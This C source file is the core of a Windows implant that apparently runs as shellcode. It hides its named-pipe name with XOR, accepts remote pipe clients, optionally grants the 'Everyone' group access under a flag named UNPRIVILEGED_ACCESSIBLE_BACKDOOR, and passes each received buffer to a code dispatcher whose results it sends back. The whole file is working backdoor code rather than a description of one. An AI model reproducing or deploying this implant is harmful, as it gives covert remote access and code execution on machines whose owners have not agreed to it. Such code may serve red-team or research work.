// Author: Diego Garcia Iglesias (dgarcia - TNT)
#define WIN32_LEAN_AND_MEAN
#pragma warning( disable : 4201 ) // Disable warning about 'nameless struct/union'

#include "windows_definitions.h"
#include "CodeDispatcher/code_dispatcher.h"

#include "constants.h"
#include "Profile/profile.h"

// HOW TO DEBUG THIS CODE WHEN BREAKPOINTS ARE NOT AVAILABLE DUE TO COMPILER SPACE OPTIMIZATION TECHNIQUES:
// - Declare this at the begginning of a function:
//     unsigned int* a = NULL;
// - Introduce this line of code when you want the program to stop
//     * a = 2;
//
// This will cause a crash because the code is trying to write a value to the address 0x0
// After that, you will have available the local variables of the program in the Visual Studio Debugger

// To stop the implant, trigger a memory corrpution by writing to the address 0x0

void ExecutionLoop(PAGENT_PROFILE pAgentProfile)
{
	unsigned char* pBuffer      = NULL;
	SIZE_T         szBufferSize = 0;
	BOOL           bSuccess     = 1;

	pBuffer = pAgentProfile->LocalAlloc(0, IO_TRANSPORT_BUFFER_SIZE);
	if (!pBuffer)
		goto cleanup;

	// TODO: Add a method to end the execution of the implant?
	// TODO: Create a crash-less code. This one will fail if heap space cannot be allocated
	// TODO: Create a way to disconnect single client connections
	// TODO: Add some kind of timeout that prevents connections hanging (and therefore deadlocking) the implant
	// Run forever
	while (pAgentProfile->ConnectNamedPipe(pAgentProfile->NamedPipeHandle, NULL))
	{
		// TODO: CHANGE THIS SAFETY FOR ASSYMETRIC KEY EXCHANGE AND SYMMETRIC KEY SHARING


		bSuccess = 1;

		// Wait for someone to connect to the pipe
		while (bSuccess)
		{
			bSuccess = pAgentProfile->ReadFile(pAgentProfile->NamedPipeHandle, pBuffer, IO_TRANSPORT_BUFFER_SIZE, &((unsigned long)szBufferSize), NULL);
			if (!bSuccess)
				continue;
			
			CodeDispatcher(pBuffer, &szBufferSize);
				
			bSuccess = pAgentProfile->WriteFile(pAgentProfile->NamedPipeHandle, pBuffer, (unsigned long)szBufferSize, &((unsigned long)szBufferSize), NULL);
		}

		// Disconnect from the client
		pAgentProfile->DisconnectNamedPipe(pAgentProfile->NamedPipeHandle);
	}

cleanup:
	if (pBuffer)
		pAgentProfile->LocalFree(pBuffer);
}

// This is the profile of the shellcode, it contains the named pipe where the implant listens.
// The string is xor-encrypted using the last char, which is the key and also the null byte terminator.
#define RAW_PROFILE { '\\', '\\', '.', '\\', 'p', 'i', 'p', 'e', '\\', 'u', 'f', 'o', 0 }

void* InitChannel(PAGENT_PROFILE pAgentProfile)
{
	unsigned char namedPipe[] = RAW_PROFILE;
	unsigned long i           = 0;
#ifdef UNPRIVILEGED_ACCESSIBLE_BACKDOOR
	SECURITY_ATTRIBUTES        securityAttributes;
	ACL_MANUAL                 my_dacl;
	SECURITY_DESCRIPTOR_MANUAL my_sd;

	// "Everyone" SID: S-1-1-0 (SECURITY_WORLD_SID_AUTHORITY)
	unsigned char everyone_sid[] = {
		1,           // Revision
		1,           // SubAuthorityCount
		0,0,0,0,0,1, // Identifier Authority = SECURITY_WORLD_SID_AUTHORITY (6 bytes, {0,0,0,0,0,1})
		0,0,0,0      // SubAuthority[0] = 0
	};

	my_dacl.AclRevision    = 2; // ACL_REVISION
	my_dacl.Sbz1           = 0;
	my_dacl.AclSize        = sizeof(ACL_MANUAL);
	my_dacl.AceCount       = 1;
	my_dacl.Sbz2           = 0;
	my_dacl.Ace.AceType    = 0; // ACCESS_ALLOWED_ACE_TYPE
	my_dacl.Ace.AceFlags   = 0; // No special flags
	my_dacl.Ace.AceSize    = sizeof(ACCESS_ALLOWED_ACE_MANUAL);
	my_dacl.Ace.AccessMask = GENERIC_READ | GENERIC_WRITE;

	// Copy the SID structure into ACE
	for (i = 0; i < sizeof(everyone_sid); i++)
		my_dacl.Ace.SidStart[i] = everyone_sid[i];

	my_sd.Revision = SECURITY_DESCRIPTOR_REVISION;
	my_sd.Sbz1     = 0;
	my_sd.Control  = SE_DACL_PRESENT;
	my_sd.Owner    = NULL;
	my_sd.Group    = NULL;
	my_sd.Sacl     = NULL;
	my_sd.Dacl     = &my_dacl;

	securityAttributes.bInheritHandle = 0;
	securityAttributes.nLength        = sizeof(SECURITY_ATTRIBUTES);
	securityAttributes.lpSecurityDescriptor = &my_sd;
#endif

	for (i = 0; i < sizeof(namedPipe); i++)
		namedPipe[i] ^= namedPipe[sizeof(namedPipe) - 1];

	return pAgentProfile->CreateNamedPipeA(
		namedPipe,
		PIPE_ACCESS_DUPLEX,
		PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT | PIPE_ACCEPT_REMOTE_CLIENTS,
		PIPE_UNLIMITED_INSTANCES,
		IO_TRANSPORT_BUFFER_SIZE,
		IO_TRANSPORT_BUFFER_SIZE,
		0,
#ifdef UNPRIVILEGED_ACCESSIBLE_BACKDOOR
		&securityAttributes
#else
		NULL
#endif
	);
}


void Run()
{
#pragma warning( push )
#pragma warning( disable : 4055 ) // Ignore cast warnings
	PAGENT_PROFILE       pAgentProfile = NULL;

	// Check that `IO_TRANSPORT_BUFFER_SIZE` is greater than `sizeof(PROTODATA) + sizeof(READ_WRITE_OPERATION)`
	// This code prevents the execution of a bad build
	// TODO: Add this check in the build process, to prevent compiling
	//       when a bad constant value is set to `IO_TRANSPORT_BUFFER_SIZE`
	if (IO_TRANSPORT_BUFFER_SIZE - sizeof(PROTODATA) - sizeof(READ_WRITE_OPERATION) <= 0)
		goto cleanup;

	// The agent profile is obtained
	pAgentProfile = ObtainAgentProfile();
	if (!pAgentProfile)
		goto cleanup;

	// Create the Named Pipe
	pAgentProfile->NamedPipeHandle = InitChannel(pAgentProfile);

	if (pAgentProfile->NamedPipeHandle != INVALID_HANDLE_VALUE)
		ExecutionLoop(pAgentProfile);
	
cleanup:
	// Free the agent profile
	if (pAgentProfile)
	{
		if (pAgentProfile->NamedPipeHandle != INVALID_HANDLE_VALUE)
			pAgentProfile->CloseHandle(pAgentProfile->NamedPipeHandle);

		FreeAgentProfile(pAgentProfile);
	}
}